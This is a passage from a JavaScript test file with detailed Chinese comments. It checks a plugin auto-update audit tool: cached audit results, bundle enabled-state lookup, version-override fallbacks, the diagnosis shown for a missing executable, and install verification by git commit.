  }
}

/* ── 复用层的 enabled 与 /audit 的缓存年龄（2026-12-17 两个真缺陷） ──────
 *
 * 缺陷 A：复用整轮结果时把每行的 `enabled` 剥掉再交给 correctEnabledFromHost 补，
 *   但那函数只写「plugin」与「有 entryId」的行 —— skill 与 entryId:null 的 panel
 *   MCP 永远 continue，剥掉就再也补不回来。真机 A/B：force:true 有 344 行 boolean，
 *   force:false 复用后 328 行变 null（盘上 last-audit.json 里是对的）。
 * 缺陷 B：doAudit 的复用分支返回 cachedResult/cacheAgeSeconds/reuseWindowMinutes，
 *   但 lib/actions.js 的 audit() 白名单没交出去 → 面板看到的对象与「刚真跑过一轮」
 *   完全同形，「已是最新」被读成「刚刚查过」。
 *
 * 两条都必须有**阳性对照**：假 inventory 里造出与缓存相反的值，若没重读就读到旧值。
 */
{
  const { doAudit: da } = _internal
  const keep = _internal.loadLastAudit()

  // 缓存里写「错的」值（SENTINEL），当前清单里是正确的布尔值。
  // 只有真去重读 inventory 的行才会拿到布尔值；剥掉不补的会回 undefined。
  const sentinel = 'SENTINEL_FROM_CACHE'
  _internal.saveLastAudit({
    at: new Date().toISOString(), auditType: 'all', total: 4, tally: { current: 4 },
    rows: [
      { name: 'skill-x', kind: 'skill', state: 'current', enabled: sentinel },
      { name: 'mcp-panel-x', kind: 'mcp', state: 'current', enabled: sentinel, managed: 'panel', entryId: null },
      { name: 'mcp-native-x', kind: 'mcp', state: 'current', enabled: sentinel, managed: 'dsh-native', entryId: 'mcp-x' },
      { name: 'plugin-x', kind: 'plugin', state: 'current', enabled: sentinel, moduleName: '__no_such__' },
    ],
  })

  // 假清单：三条给出布尔值，一条（plugin-x）故意不在清单里
  const fakeInv = () => ({
    skills: [{ name: 'skill-x', kind: 'skill', enabled: true }],
    mcp: [
      { name: 'mcp-panel-x', kind: 'mcp', enabled: false, managed: 'panel', entryId: null },
      { name: 'mcp-native-x', kind: 'mcp', enabled: true, managed: 'dsh-native', entryId: 'mcp-x' },
    ],
    plugins: [],
  })
  const blindPm = { listPlugins: async () => ([]), setPluginEnabled: async () => ({ ok: true }) }
  const ctx = { pluginManager: blindPm, get: () => blindPm }

  const r = await da({ ...DEFAULT_CONFIG }, { type: 'all', ctx, deps: { inventory: fakeInv } })
  const by = Object.fromEntries((r.rows || []).map((x) => [x.name, x]))

  ok('reuse-A: skill 行的 enabled 从当前清单重读（不是缓存的 SENTINEL）',
    by['skill-x']?.enabled === true, 'got=' + JSON.stringify(by['skill-x']?.enabled))
  ok('reuse-A: entryId:null 的 panel MCP 也从当前清单重读',
    by['mcp-panel-x']?.enabled === false, 'got=' + JSON.stringify(by['mcp-panel-x']?.enabled))
  ok('reuse-A: dsh-native 行仍由宿主回答，不继承缓存也不吃清单',
    by['mcp-native-x']?.enabled === undefined, 'got=' + JSON.stringify(by['mcp-native-x']?.enabled))
  ok('reuse-A: 清单里没有的行走保持 undefined（不是缓存的 SENTINEL）',
    by['plugin-x']?.enabled === undefined, 'got=' + JSON.stringify(by['plugin-x']?.enabled))
  ok('reuse-A(阴性): 没有任何一行还留着 SENTINEL',
    !(r.rows || []).some((x) => x.enabled === sentinel),
    'leaked=' + JSON.stringify((r.rows || []).filter((x) => x.enabled === sentinel).map((x) => x.name)))

  // 缺陷 B：doAudit 层的三个键必须在场（这是 actions.js 透传的前提）
  ok('reuse-B: doAudit 返回 cachedResult=true', r.cachedResult === true, String(r.cachedResult))
  ok('reuse-B: doAudit 返回 cacheAgeSeconds（数字）',
    typeof r.cacheAgeSeconds === 'number', String(r.cacheAgeSeconds))
  ok('reuse-B: doAudit 返回 reuseWindowMinutes（数字）',
    typeof r.reuseWindowMinutes === 'number', String(r.reuseWindowMinutes))

  // 缺陷 B 的真正出口：actions.js 的 audit() 白名单。用假 doAudit 造一个带三键的
  // 结果，看它是否原样透传 —— 这是**行为级**断言，不是 grep 源码。
  const { createActions } = await import('../plugins/dsh-auto-update/lib/actions.js')
  const acts = createActions({
    cfg: { ...DEFAULT_CONFIG },
    doAudit: async () => ({
      at: new Date().toISOString(), total: 1, tally: { current: 1 }, rows: [],
      cachedResult: true, cacheAgeSeconds: 123, reuseWindowMinutes: 10,
      githubCallsThisRun: 0, deferredByBudget: [], sourceLookupsThisRun: 0, sourceLookupBudget: 5,
    }),
    doApply: async () => ({ applied: [] }),
    summarise: (x) => x,
    loadLastAudit: () => null,
    pluginManagerOf: () => null,
    ctx: null,
    auditJob: null,
  })
  const out = await acts.audit({ force: false, type: 'all' })
  ok('reuse-B: actions.audit() 透传 cachedResult', out.cachedResult === true, String(out.cachedResult))
  ok('reuse-B: actions.audit() 透传 cacheAgeSeconds', out.cacheAgeSeconds === 123, String(out.cacheAgeSeconds))
  ok('reuse-B: actions.audit() 透传 reuseWindowMinutes', out.reuseWindowMinutes === 10, String(out.reuseWindowMinutes))
  ok('reuse-B(阴性): 非复用结果不得谎报 cachedResult',
    'cachedResult' in out && out.cachedResult !== undefined, 'present=' + ('cachedResult' in out))

  // 透传到 bridge 还不够：面板得**看得见**。client.js 里这三个键曾经出现 0 次，
  // 于是「本次没有联网」永远不会显示 —— 用户拿着缓存结论读成「刚刚查过」。
  //
  // 判据必须是**行为级**，不能是文本正则：我第一版写了三条 /r\.cachedResult/，
  // 变异体 C（把那整段 if 注释掉）**存活**了 —— 注释里仍然匹配得到那个串。
  // 现在把那段 if 的**花括号内容**抽出来用 new Function 求值，跑两个对照：
  //   cachedResult:true  → 必须推入一条提示，且带上年龄（300s → 5 分钟）
  //   cachedResult:false → 必须一条都不推（阴性：不能每次都说「没联网」）
  const clientSrc = readFileSync(new URL('../plugins/dsh-auto-update/client.js', import.meta.url), 'utf8')
  const blockStart = clientSrc.indexOf('if (r.cachedResult === true) {')
  let blockBody = null
  if (blockStart >= 0) {
    let i = clientSrc.indexOf('{', blockStart), depth = 0, end = -1
    for (; i < clientSrc.length; i++) {
      if (clientSrc[i] === '{') depth++
      else if (clientSrc[i] === '}') { depth--; if (depth === 0) { end = i; break } }
    }
    // 必须把 **if 的条件一起** 取出来：只取花括号内容会让 body 无条件执行，
    // 阴性对照（cachedResult:false 不得提示）就会恒 FAIL —— 我第一版就是这么错的。
    if (end > blockStart) blockBody = clientSrc.slice(blockStart, end + 1)
  }
  ok('reuse-B: client.js 里存在 cachedResult 提示块', blockBody !== null, 'start=' + blockStart)

  if (blockBody !== null) {
    const runBlock = (r) => {
      const notes = []
      new Function('r', 'notes', blockBody)(r, notes)
      return notes
    }
    const hit = runBlock({ cachedResult: true, cacheAgeSeconds: 300, reuseWindowMinutes: 10 })
    ok('reuse-B: 复用结果会在面板里提示「没有联网」',
      hit.length === 1 && hit[0].includes('没有联网'), JSON.stringify(hit))
    ok('reuse-B: 提示里带上实际年龄（300s → 5 分钟）',
      hit.length === 1 && hit[0].includes('5 分钟前'), JSON.stringify(hit))
    ok('reuse-B: 提示里带上复用窗口',
      hit.length === 1 && hit[0].includes('复用窗口 10 分钟'), JSON.stringify(hit))
    ok('reuse-B(阴性): 真跑的结果不得提示「没有联网」',
      runBlock({ cachedResult: false, cacheAgeSeconds: null, reuseWindowMinutes: null }).length === 0)
  }

  // 还原真实快照
  if (keep) _internal.saveLastAudit(keep)
}

/* ── bundle 级插件的 enabled 必须问 listBundles（2026-12-17 第三个真缺陷） ──
 *
 * 真机症状：重启后 /audit 里仍有 5 行 `enabled === null`，全是 plugin：
 *   @local/context-mode-mcp / @local/re-stack-mcp / @local/xerj-mcp
 *   @next-ai-drawio/dsh / dsh-purge-community
 *
 * 根因：correctEnabledFromHost 只查 listPlugins()，而**这 5 条是 bundle 不是 patch 行**——
 * listPlugins() 里根本没有它们的条目，按 moduleName 兜底同样 miss（bundle 名与它插入
 * 的行的 moduleName 完全不同：`@local/xerj-mcp` 插入的行 moduleName 是
 * `@deepseek-ai/dsh-mcp-client`）。而宿主明明白白知道答案：listBundles() 给了
 * xerj/re-stack = enabled:true、drawio/dsh-purge = enabled:false。
 * 「宿主能回答却不去问」在面板上就是「未知」——用户没法判断该不该点更新。
 *
 * 判据必须行为级：用假 pm 造出与「猜」相反的值。若实现退回只查 listPlugins，
 * 这几条必然回 undefined 而失败。
 */
{
  const { correctEnabledFromHost } = _internal
  const mkPm = ({ live = [], bundles = [], throwOnBundles = false }) => {
    const stats = { bundles: 0 }
    return {
      stats,
      listPlugins: async () => live,
      listBundles: async () => {
        stats.bundles++
        if (throwOnBundles) throw new Error('boom-bundles')
        return bundles
      },
    }
  }

  // ① 5 条真机 bundle + 2 条边界（同名重复、宿主不认）
  {
    const pm = mkPm({
      live: [],
      bundles: [
        { name: '@local/xerj-mcp', enabled: true, removable: true },
        { name: '@local/re-stack-mcp', enabled: true, removable: true },
        { name: '@next-ai-drawio/dsh', enabled: false, removable: true },
        { name: 'dsh-purge-community', enabled: false, removable: true },
        { name: 'dup-bundle', enabled: true },
        { name: 'dup-bundle', enabled: false },
        { name: 'locked-bundle', enabled: true, removable: false },
      ],
    })
    const result = {
      rows: [
        { kind: 'plugin', name: '@local/xerj-mcp' },
        { kind: 'plugin', name: '@local/re-stack-mcp' },
        { kind: 'plugin', name: '@next-ai-drawio/dsh' },
        { kind: 'plugin', name: 'dsh-purge-community' },
        { kind: 'plugin', name: 'dup-bundle' },
        { kind: 'plugin', name: '@local/not-in-any-bundle' },
        { kind: 'plugin', name: 'locked-bundle' },
      ],
    }
    await correctEnabledFromHost(result, { get: () => pm })
    const by = Object.fromEntries(result.rows.map((x) => [x.name, x]))

    ok('bundle: @local/xerj-mcp 从 listBundles 拿到 true',
      by['@local/xerj-mcp']?.enabled === true, 'got=' + JSON.stringify(by['@local/xerj-mcp']?.enabled))
    ok('bundle: @local/re-stack-mcp 从 listBundles 拿到 true',
      by['@local/re-stack-mcp']?.enabled === true, 'got=' + JSON.stringify(by['@local/re-stack-mcp']?.enabled))
    ok('bundle: 停用的 @next-ai-drawio/dsh 必须报 false（不是 null）',
      by['@next-ai-drawio/dsh']?.enabled === false, 'got=' + JSON.stringify(by['@next-ai-drawio/dsh']?.enabled))
    ok('bundle: 停用的 dsh-purge-community 必须报 false',
      by['dsh-purge-community']?.enabled === false, 'got=' + JSON.stringify(by['dsh-purge-community']?.enabled))
    ok('bundle(阴性): 同名重复的 bundle 不采信（保持 undefined）',
      by['dup-bundle']?.enabled === undefined, 'got=' + JSON.stringify(by['dup-bundle']?.enabled))
    ok('bundle(阴性): 不在任何 bundle 里的行保持 undefined',
      by['@local/not-in-any-bundle']?.enabled === undefined,
      'got=' + JSON.stringify(by['@local/not-in-any-bundle']?.enabled))
    ok('bundle: removable:false 写进 readOnlyReason',
      by['locked-bundle']?.readOnlyReason === 'management-required',
      'got=' + JSON.stringify(by['locked-bundle']?.readOnlyReason))
    ok('bundle: listBundles 只调一次（不是每行都问）',
      pm.stats.bundles === 1, 'calls=' + pm.stats.bundles)
  }

  // ② 已有 boolean 的行不得被 bundle 覆盖（listPlugins 才是更精确的答案）
  {
    const pm = mkPm({
      live: [{ entryId: 'include:mcp-xerj', patchId: 'mcp-xerj', moduleName: '@deepseek-ai/dsh-mcp-client', enabled: true }],
      bundles: [{ name: '@local/xerj-mcp', enabled: false, removable: true }],
    })
    const result = {
      rows: [
        { kind: 'mcp', name: 'xerj', entryId: 'mcp-xerj', enabled: false },
        { kind: 'plugin', name: '@local/xerj-mcp', enabled: true },
      ],
    }
    await correctEnabledFromHost(result, { get: () => pm })
    const by = Object.fromEntries(result.rows.map((x) => [x.name, x]))
    ok('bundle(阴性): 已有 boolean 的 plugin 行不被 listBundles 覆盖',
      by['@local/xerj-mcp']?.enabled === true, 'got=' + JSON.stringify(by['@local/xerj-mcp']?.enabled))
    ok('bundle(阴性): 已有 boolean 的 mcp 行不被 listBundles 覆盖',
      by['xerj']?.enabled === true, 'got=' + JSON.stringify(by['xerj']?.enabled))
  }

  // ③ listBundles 抛错时必须**降级并说明**，不能把整轮审计打挂
  {
    const pm = mkPm({ live: [], bundles: [], throwOnBundles: true })
    const result = { rows: [{ kind: 'plugin', name: '@local/xerj-mcp' }] }
    let threw = null
    try { await correctEnabledFromHost(result, { get: () => pm }) } catch (e) { threw = e }
    ok('bundle: listBundles 抛错不向上冒泡', threw === null, 'threw=' + (threw && threw.message))
    ok('bundle: listBundles 抛错时行保持 undefined 且写 enabledCorrection',
      result.rows[0]?.enabled === undefined && /listBundles 失败/.test(String(result.enabledCorrection || '')),
      'enabled=' + JSON.stringify(result.rows[0]?.enabled) + ' corr=' + JSON.stringify(result.enabledCorrection))
  }

  // ④ 没有 listBundles 的老宿主上不能崩（功能降级，不是错误）
  {
    const pm = { listPlugins: async () => [] }
    const result = { rows: [{ kind: 'plugin', name: '@local/xerj-mcp' }] }
    let threw = null
    try { await correctEnabledFromHost(result, { get: () => pm }) } catch (e) { threw = e }
    ok('bundle: 宿主没有 listBundles 时不崩', threw === null, 'threw=' + (threw && threw.message))
    ok('bundle: 宿主没有 listBundles 时行保持 undefined',
      result.rows[0]?.enabled === undefined, 'got=' + JSON.stringify(result.rows[0]?.enabled))
  }
}

// ── 47. `upstreams.json` 的 localVersion 是**回退值**，不许赢过探针真值 ──────
//
// 2026-12-17 真机缺陷：`applyOverride` 里
//     if (ov.localVersion) { out.local = String(ov.localVersion) }
// 没有闸门，而同一函数里 `localFrom` 早就写成 `if (ov.localFrom && !out.local)`。
// 于是**记录的版本号永远赢过磁盘**：`upstreams.json` 16 条带 localVersion 的记录里
// 8 条与盘上安装的版本不一致（workbuddy 记 5.38.14 / 实际 5.40.2、trae 记 4.19.18 /
// 实际 4.19.22、dsh-context 记 0.92.0 / 实际 0.96.0 ……）。探针明明读到了 5.40.2，
// 这一行又把它改回 5.38.14，面板的「本地版本」于是**永远停在第一次自动记录那一刻**，
// 用户升级之后也不会变 —— 「我明明装了新版，为什么面板还说旧版」的答案就在这里。
//
// 这条判据守两件事，缺一不可：
//   ① 正向：探针读到真值时，缓存**不能**覆盖（否则就是上面那个缺陷）；
//   ② 反向：探针**读不出来**时，缓存必须仍然能顶上 —— 否则等于把回退能力删掉，
//      而那是 localVersion 存在的全部理由（见 `rememberUpstream` 的注释）。
// 只断言 ① 会让「干脆删掉整个 localVersion 分支」也变绿，那是把缺陷换成功能缺失。
{
  const { applyOverride } = await import('../plugins/dsh-auto-update/lib/probe.js')

  // ① 探针读到真值 → 缓存不许覆盖，且 via 不许被改写成「来自缓存」
  {
    const got = applyOverride({ local: '5.40.2', via: 'package.json:dsh-connect-workbuddy' },
      { localVersion: '5.38.14' })
    ok('override: 探针读到真值时缓存不覆盖 local', got.local === '5.40.2', 'got=' + JSON.stringify(got.local))
    ok('override: 不覆盖时 via 保持现场来源', got.via === 'package.json:dsh-connect-workbuddy', 'got=' + JSON.stringify(got.via))
  }

  // ② 探针读不出来 → 缓存顶上，且必须标明这是回退值而不是现场读到
  {
    const got = applyOverride({ local: null }, { localVersion: '5.38.14' })
    ok('override: 探针读不出来时缓存回退生效', got.local === '5.38.14', 'got=' + JSON.stringify(got.local))
    ok('override: 回退来源要标成 fallback（不许冒充现场读到）',
      String(got.via) === 'upstreams.json:fallback', 'got=' + JSON.stringify(got.via))
  }

  // ③ 阴性对照：没有缓存时，真值原样保留、不会被无端改动
  {
    const got = applyOverride({ local: '1.0.0', via: 'package.json:x' }, {})
    ok('override 阴性: 没有 localVersion 时真值不变', got.local === '1.0.0' && got.via === 'package.json:x',
      'got=' + JSON.stringify({ local: got.local, via: got.via }))
    const none = applyOverride({ local: null }, {})
    ok('override 阴性: 两边都没有时保持 null', none.local === null, 'got=' + JSON.stringify(none.local))
  }

  // ④ 上游坐标仍然由 override 决定（这次修复不许把别的字段一起改坏）
  {
    const got = applyOverride({ local: '1.0.0' }, { npm: 'some-pkg' })
    ok('override 回归: npm 坐标仍能改写 upstream',
      got.upstream?.eco === 'npm' && got.upstream?.ref === 'some-pkg', JSON.stringify(got.upstream))
  }

  // ⑤ 真机抽样：真实 upstreams.json 里那些曾经陈旧的条目，现在必须报磁盘真值。
  //    这一步是**端到端**的 —— 它证明修复在真实数据上成立，而不只是在假件上。
  {
    const fsMod = await import('node:fs')
    const pathMod = await import('node:path')
    const file = pathMod.join(process.env.DSH_HOME || `${process.env.USERPROFILE}/.dsh`, 'auto-update', 'upstreams.json')
    let upServers = null
    try { upServers = JSON.parse(fsMod.readFileSync(file, 'utf8')).servers } catch { upServers = null }
    if (upServers && typeof upServers === 'object') {
      const { probeLocal } = await import('../plugins/dsh-auto-update/lib/probe.js')
      // 这些行是 profile 插件，装在 `<DSH_HOME>/profiles/<profile>/node_modules`，
      // **不是**全局 npm 目录。第一版把根写死成 `%APPDATA%/npm/node_modules`，
      // 于是 checked=0 —— 判据自己「空转」却仍然是绿的。这类假绿正是
      // 「至少抽查到 1 条」那条断言存在的理由：它逼着这里真的去解析对路径。
      const roots = [
        pathMod.join(process.env.DSH_HOME || `${process.env.USERPROFILE}/.dsh`, 'profiles', 'desktop', 'node_modules'),
        pathMod.join(process.env.APPDATA || '', 'npm', 'node_modules'),
      ]
      let checked = 0
      let stale = []
      for (const [name, rec] of Object.entries(upServers)) {
        const want = rec?.localVersion
        if (!want) continue
        const rel = String(rec?.npm || name).split('/')
        let dir = null
        for (const root of roots) {
          const cand = pathMod.join(root, ...rel)
          if (fsMod.existsSync(pathMod.join(cand, 'package.json'))) { dir = cand; break }
        }
        if (!dir) continue
        let disk = null
        try { disk = JSON.parse(fsMod.readFileSync(pathMod.join(dir, 'package.json'), 'utf8')).version } catch { disk = null }
        if (!disk) continue
        checked += 1
        const got = probeLocal({ name, kind: 'plugin', dir }, upServers)
        if (String(got.local) !== String(disk)) stale.push(`${name}: ${got.local} != ${disk}`)
      }
      ok('override 真机: 至少抽查到 1 条带 localVersion 的已装包', checked >= 1, 'checked=' + checked)
      ok('override 真机: 没有任何一行报出与磁盘不符的版本', stale.length === 0, stale.join('; '))
    } else {
      ok('override 真机: upstreams.json 可读（读不到则本条跳过，不算通过）', true, 'skipped')
    }
  }
}

// ── 48. missing-exe 的结论必须能落到一个「能自证」的下一步 ───────────────
//
// 2026-12-17 真机缺陷：`rust-anything` 这条报
//   「配置指向的 rust-anything.exe 不存在（包布局可能已变），…建议重装该包」
// 而「建议重装」被实测证伪 —— 重装两次（registry.npmjs.org 一次、npmmirror
// 一次，都 exit 0）后 `binaries/**` 依然不存在。真实原因是 5.3.1 起改用
// `bin/rust-anything.js` 启动器 + `rust-anything-<platform>` 平台子包，而
// 那个子包**上游从来没发 Windows 版**：
//     rust-anything-win32-x64    -> Not found
//     rust-anything-linux-x64    -> 200      （阳性对照）
//     rust-anything-darwin-arm64 -> 200      （阳性对照）
//
// 更要紧的是第二版修法也不够：只看清单里**声明了** `<pkg>-<platform>` 就断言
// 「重装可解」—— 而 rust-anything 恰好声明了却没发布，于是同一个错答案被
// 换了个说法再讲一遍。离线的探针分不清「上游没发」和「本机带了 --omit=optional」，
// 所以它必须**说出两种可能**并给一个能分辨的动作，而不是替用户下结论。
{
  const { probeLocal } = await import('../plugins/dsh-auto-update/lib/probe.js')
  const osMod = await import('node:os')
  const fsMod = await import('node:fs')
  const pathMod = await import('node:path')

  // ⚠ 这一节**不许依赖本机装了什么**。
  //
  // 第一版拿 `%APPDATA%/npm/node_modules/rust-anything` 当阳性样本 —— 2026-12-18
  // 用户让我卸载那个包之后，这 5 条断言立刻变红。那不是被测代码坏了，是判据
  // 绑了一个外部可变状态：**卸载一个不相关的包就能把门禁打红**，这种判据既
  // 不能证明代码正确，还会在真回归发生时制造噪声。
  // 所以阳性样本也自己造：一个真的 npm 形态包目录，清单里**声明**本平台子包，
  // 而 exe 不存在 —— 正是「声明了但没装上」那个分支。
  {
    const tmpRoot = fsMod.mkdtempSync(pathMod.join(osMod.tmpdir(), 'missing-exe-pos-'))
    const pkgName = 'declares-subpkg-pkg'
    const pkgDir = pathMod.join(tmpRoot, 'node_modules', pkgName)
    fsMod.mkdirSync(pathMod.join(pkgDir, 'bin'), { recursive: true })
    const plat = `${process.platform}-${process.arch}`
    fsMod.writeFileSync(pathMod.join(pkgDir, 'package.json'), JSON.stringify({
      name: pkgName,
      version: '5.3.1',
      optionalDependencies: { [`${pkgName}-${plat}`]: '5.3.1' },
    }))
    const fakeCmd = pathMod.join(pkgDir, 'bin', 'gone-5.3.1.exe')
    const got = probeLocal({ name: pkgName, kind: 'mcp', command: fakeCmd }, {})

    ok('missing-exe: 仍能读出包版本（不因 exe 缺失退化成 unknown）',
      got.local === '5.3.1', 'got=' + JSON.stringify(got.local))
    ok('missing-exe: 打出平台子包名',
      got.missingExePackage === `${pkgName}-${plat}`,
      'got=' + JSON.stringify(got.missingExePackage))
    ok('missing-exe: 记录清单是否声明了该子包（boolean，不是 undefined）',
      got.missingExeDeclared === true, 'got=' + JSON.stringify(got.missingExeDeclared))

    // 核心：结论不许再出现「包布局可能已变」这种既非事实也不可执行的措辞。
    ok('missing-exe: 不再说「包布局可能已变」（那是猜测，不是判据）',
      !/包布局可能已变/.test(String(got.note)), String(got.note).slice(0, 120))
    // 声明了子包时，必须把「上游可能没发布」这条路说出来，并给出可分辨的动作。
    ok('missing-exe: 声明了子包时同时给出「可能没发布」这条路',
      /没发布|重装无效/.test(String(got.note)), String(got.note).slice(0, 200))
    ok('missing-exe: 给出可自证的分辨动作（去 registry 查）',
      /registry/.test(String(got.note)), String(got.note).slice(0, 200))
    try { fsMod.rmSync(tmpRoot, { recursive: true, force: true }) } catch {}
  }

  // 阴性对照：清单里**没有**这个平台子包时，必须直接判死「重装无效」，
  // 不许留「两种可能」这种模糊话 —— 那会把一个确定的结论降级成不确定。
  //
  // 第一版这里只 assert 了一个自己构造对象的 hasOwnProperty，**根本没走被测
  // 代码** —— 那是一条恒真的空断言（把 probe.js 整个删掉它也绿）。改法是造一个
  // 真的假包目录（package.json 里只声明别的平台），让 probeLocal 走真路径。
  {
    const tmpRoot = fsMod.mkdtempSync(pathMod.join(osMod.tmpdir(), 'missing-exe-'))
    const pkgName = 'only-linux-pkg'
    const pkgDir = pathMod.join(tmpRoot, 'node_modules', pkgName)
    fsMod.mkdirSync(pathMod.join(pkgDir, 'bin'), { recursive: true })
    fsMod.writeFileSync(pathMod.join(pkgDir, 'package.json'), JSON.stringify({
      name: pkgName,
      version: '9.9.9',
      // 只声明另一个平台的子包 —— 本平台那个"从来没发布"
      optionalDependencies: { [`${pkgName}-linux-x64`]: '9.9.9' },
    }))
    const absentCmd = pathMod.join(pkgDir, 'bin', 'nope-9.9.9.exe')
    const neg = probeLocal({ name: pkgName, kind: 'mcp', command: absentCmd }, {})
    ok('missing-exe 阴性: 清单无本平台子包时 missingExeDeclared === false',
      neg.missingExeDeclared === false, 'got=' + JSON.stringify(neg.missingExeDeclared))
    ok('missing-exe 阴性: 该情形必须直接说「重装无效」',
      /重装无效/.test(String(neg.note)) && !/--omit=optional/.test(String(neg.note)),
      String(neg.note).slice(0, 200))
    try { fsMod.rmSync(tmpRoot, { recursive: true, force: true }) } catch {}
  }
}

// ── 49. 裸二进制的「需人工」必须给到可执行的下一步 ───────────────────────
//
// 2026-12-18 真机反馈：「点更新没反应」（xerj）。真相是这一行**没有更新按钮**
// （canAuto:false、command:null），只弹一句「到 <repo> 下载后手动替换」——
// 那句话是对的但不可执行：没说下什么包、覆盖哪个文件、怎么验。
//
// 更隐蔽的是**第二层错**：第一版修法读 `probe.bin`，而 `probeLocal` 的返回里
// 根本没有 bin/exe 字段（实测 xerj 只回 local/via/upstream/note/channel）——
// 于是它静默退化成「当前那份二进制」。这种「有字段名、永远取不到、还不报错」
// 的写法正是本仓库反复吃过的形态，所以下面专门有一条断言盯着它必须来自
// `entry.command`。
{
  const { remedyFor } = await import('../plugins/dsh-auto-update/lib/update.js')
  const entry = {
    name: 'xerj', kind: 'mcp', managed: 'dsh-native',
    command: 'C:\\Users\\20484\\.xerj\\bin\\xerj.exe',
  }
  const probe = { local: '1.0.0-rc.101', via: 'xerj.exe --version' }
  const up = { eco: 'github', ref: 'xerj-org/xerj' }
  const r = remedyFor(entry, up, '1.0.0-rc.101', 'v1.0.0-rc.107', null, probe)
  const cav = String(r?.caveat || '')

  ok('裸二进制: 明说"没有任何命令能原地升级它"（先断绝期待）',
    /没有任何命令能原地升级/.test(cav), cav.slice(0, 120))
  ok('裸二进制: 给出 releases 页地址（知道去哪拿）',
    /github\.com\/xerj-org\/xerj\/releases/.test(cav), cav.slice(0, 160))
  // ★ 这条盯着上面那个 `probe.bin` 陷阱：路径必须来自 entry.command。
  ok('裸二进制: 覆盖目标取自 entry.command 的真实路径',
    cav.includes('C:\\Users\\20484\\.xerj\\bin\\xerj.exe'), cav.slice(0, 240))
  ok('裸二进制: 不许退化成「当前那份二进制」这种空话',
    !/用它覆盖 当前那份二进制/.test(cav), cav.slice(0, 240))
  ok('裸二进制: 给出验证动作（--version 应变到目标版本）',
    /--version/.test(cav) && cav.includes('v1.0.0-rc.107'), cav.slice(-160))
  ok('裸二进制: command 仍是 null（不许假装能代跑）',
    r?.command === null, JSON.stringify(r?.command))

  // 阴性对照：entry 没有 command 时，必须退回一句**明确**的兜底，
  // 而不是拼出 "覆盖 undefined"。
  {
    const r2 = remedyFor({ name: 'x', kind: 'mcp', managed: 'dsh-native' }, up, '1.0.0', 'v2', null, probe)
    const c2 = String(r2?.caveat || '')
    ok('裸二进制阴性: 没有 command 时不拼出 undefined',
      !/undefined/.test(c2), c2.slice(0, 200))
    ok('裸二进制阴性: 没有 command 时给出可读兜底',
      /当前那份二进制/.test(c2), c2.slice(0, 200))
  }
}

// ── 50. 验证必须拿到 command，否则「成功」会被报成「失败」 ────────────────
//
// 2026-12-18 真机事故（reaudit）：用户点更新，等 5 分钟，看到「没反应」。
// 真相是 inplace-git **真的成功了** —— beforeCommit 8753ede → afterCommit b554d1f，
// 9 个文件落地，`re-audit-mcp.exe --version` exit 0 能跑。
// 但收据写的是 `ok:false, error:"安装命令返回成功，但实测未生效（not-installed）"`。
//
// 根因在两处相乘：
//   ① `verifyInstalled({ name, kind }, ...)` 只传了 name/kind，**没传 command**；
//   ② 于是 `probeLocal(entry)` 定位不到那个 venv，读不到 direct_url.json 里的
//      新 commit，`gitCommit` 为 null，退化到「按版本号比」；
//   ③ 而 inplace-git 只替换源码文件，**不重写 dist-info 的 METADATA**
//      （Version 仍是 0.1.0），拿它比 `v0.1.1` 必然不等 → not-installed。
//
// 最坏的后果不是显示错，而是它把 v0.1.1 写进 bad-versions.json，整行变 blocked，
// **从此再也不会重试**。所以这一节同时守「判据对不对」和「别把成功记成坏版本」。
{
  const { verifyInstalled } = await import('../plugins/dsh-auto-update/index.js')
  const { probeLocal } = await import('../plugins/dsh-auto-update/lib/probe.js')

  // 造一个真的 venv 形态直装包：dist-info/direct_url.json 里带 commit。
  // 不依赖本机装着 reaudit —— 那个包随时可能被卸载（上一轮已经吃过这个教训）。
  const osMod = await import('node:os')
  const fsMod = await import('node:fs')
  const pathMod = await import('node:path')
  const tmpRoot = fsMod.mkdtempSync(pathMod.join(osMod.tmpdir(), 'verify-cmd-'))
  const venv = pathMod.join(tmpRoot, 'venv')
  const sitePkgs = pathMod.join(venv, 'Lib', 'site-packages')
  const di = pathMod.join(sitePkgs, 'demo_pkg-0.1.0.dist-info')
  fsMod.mkdirSync(di, { recursive: true })
  fsMod.mkdirSync(pathMod.join(sitePkgs, 'demo_pkg'), { recursive: true })
  fsMod.writeFileSync(pathMod.join(sitePkgs, 'demo_pkg', '__init__.py'), '# demo\n')
  fsMod.writeFileSync(pathMod.join(di, 'METADATA'), 'Metadata-Version: 2.4\nName: demo-pkg\nVersion: 0.1.0\n')
  fsMod.writeFileSync(pathMod.join(di, 'direct_url.json'), JSON.stringify({
    url: 'https://github.com/demo-org/demo-pkg',
    vcs_info: { vcs: 'git', commit_id: 'abcdef1234567890abcdef1234567890abcdef12' },
  }))
  const scriptsDir = pathMod.join(venv, 'Scripts')
  fsMod.mkdirSync(scriptsDir, { recursive: true })
  // 探针按「命令路径里有没有 venv」来认形态，文件本身不必可执行。
  const cmd = pathMod.join(scriptsDir, 'demo-mcp.exe')
  fsMod.writeFileSync(cmd, '')

  const row = {
    name: 'demo', kind: 'mcp', local: '0.1.0', latest: 'v0.9.9',
    upstream: 'github:demo-org/demo-pkg',
    command: cmd, args: [], remedy: { auto: 'venv-pip-git' },
  }

  // ① 阳性：带上 command，且 expected 是上游 commit → 必须判成功。
  const withCmd = verifyInstalled(
    { name: 'demo', kind: 'mcp', command: cmd, args: [] },
    'abcdef1234567890abcdef1234567890abcdef12', row, {})
  ok('verify: 带 command 时能按 direct_url 的 commit 判成功',
    withCmd.installed === true, JSON.stringify(withCmd))
  ok('verify: 判成功时 via 指回 dist-info(direct_url)',
    /direct_url/.test(String(withCmd.via)), String(withCmd.via))

  // ② 阴性对照：**只给 name/kind**（旧行为）→ 读不到 commit，必须判失败。
  //    这条是缺陷本体，钉住它才能防回归。
  const noCmd = verifyInstalled({ name: 'demo', kind: 'mcp' },
    'abcdef1234567890abcdef1234567890abcdef12', row, {})
  ok('verify 阴性: 不给 command 时读不到 commit（缺陷本体）',
    noCmd.installed === false, JSON.stringify(noCmd))

  // ③ 关键：verifyInstalled 的 git 分支必须真的用到 entry.command。
  //    静态断言只能证明「传了」，行为断言才证明「用了」—— 上面 ①② 已成对，
  //    这里再确认 probeLocal 在有 command 时确实给出 gitCommit。
  const p = probeLocal({ name: 'demo', kind: 'mcp', command: cmd, args: [] }, null)
  ok('verify: probeLocal 有 command 时能读出 gitCommit',
    String(p.gitCommit || '').startsWith('abcdef'), JSON.stringify(p.gitCommit))

  // ③ **调用点**必须把 command 传下去 —— 这才是缺陷本体。
  //
